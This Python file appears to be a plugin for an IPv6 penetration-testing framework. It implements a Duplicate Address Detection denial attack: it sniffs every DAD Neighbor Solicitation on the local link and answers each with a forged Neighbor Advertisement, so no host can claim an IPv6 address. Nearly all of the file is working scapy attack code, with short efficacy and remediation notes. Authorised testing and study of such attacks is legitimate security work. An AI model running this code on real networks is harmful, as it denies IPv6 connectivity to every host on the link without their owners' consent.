"""Duplicate Address Detection denial (survey 2.2.3) - a reactive attack.

Root cause: before using a new address a host runs DAD, sending a Neighbor
Solicitation for it from the unspecified source (::). If anyone answers, the host
treats the address as taken and gives up on it (RFC 4862 / RFC 3756). By answering
*every* DAD probe, an attacker prevents any host on the link from configuring an
address - no IPv6 connectivity.

This is the reference reactive plugin: the engine owns the sniff loop; we just declare
the BPF filter and craft one reply per captured solicitation. ``synthetic_trigger``
lets a dry-run preview the reply without listening.
"""
from __future__ import annotations

from scapy.layers.inet6 import (
    ICMPv6ND_NA,
    ICMPv6ND_NS,
    ICMPv6NDOptDstLLAddr,
    IPv6,
)
from scapy.layers.l2 import Ether

from ptjanus6.core import wire
from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption


class DADDenial(AttackPlugin):
    id = "nd-dad-dos"
    name = "Duplicate Address Detection denial"
    category = "nd"
    aliases = ("dad-dos", "dad")
    description = (
        "Answer every DAD Neighbor Solicitation (from ::) with a Neighbor Advertisement, "
        "so no host on the link can ever claim an address."
    )
    survey_ref = "2.2.3"
    rfc_refs = ("RFC 3756 Sec 4.2", "RFC 4862 Sec 5.4")
    efficacy = (
        "Local link only, against hosts doing SLAAC/DAD (RFC 4862); the attacker must see and "
        "race each DAD NS. SAVI/DAD-proxy protection or static addressing defeats it."
    )
    severity = "high"
    reactive = True
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("target-addr", "only deny DAD for this IPv6 address (default: any DAD)",
                         default=None),
            PluginOption("lladdr", "Target Link-Layer Address to claim in the NA (default: smac)",
                         default=None),
        ]

    def sniff_filter(self, ctx: AttackContext) -> str:
        # ICMPv6 Neighbor Solicitations; we further check the unspecified source in respond().
        return "icmp6 and ip6[40] == 135"

    def _is_dad(self, trigger) -> bool:
        return (
            trigger is not None
            and trigger.haslayer(ICMPv6ND_NS)
            and trigger.haslayer(IPv6)
            and trigger[IPv6].src == "::"
        )

    def respond(self, ctx: AttackContext, trigger) -> list:
        if not self._is_dad(trigger):
            return []
        target = trigger[ICMPv6ND_NS].tgt
        only = ctx.opt("target-addr")
        if only and target != only:
            return []
        lladdr = ctx.opt("lladdr") or ctx.src_mac
        # DAD defence NAs go to all-nodes with the Override flag set (RFC 4862 Sec 5.4.4).
        eth = wire.ether_for(wire.ALL_NODES, ctx.src_mac)
        na = ICMPv6ND_NA(tgt=target, R=0, S=0, O=1)
        return [eth / IPv6(src=target, dst=wire.ALL_NODES, hlim=255)
                / na / ICMPv6NDOptDstLLAddr(lladdr=lladdr)]

    def synthetic_trigger(self, ctx: AttackContext):
        """A representative DAD probe so dry-run can preview the reply."""
        tgt = ctx.opt("target-addr") or "2001:db8::1"
        snma = wire.unspecified_solicited_node(tgt)
        return (Ether(src="02:00:00:00:00:aa", dst=wire.ipv6_multicast_mac(snma))
                / IPv6(src="::", dst=snma, hlim=255)
                / ICMPv6ND_NS(tgt=tgt))

    def remediation(self) -> str:
        return (
            "Enable SAVI/ND inspection and rate-limit/validate DAD on the switch so a "
            "single port cannot answer every solicitation; SEND (RFC 3971) authenticates ND."
        )
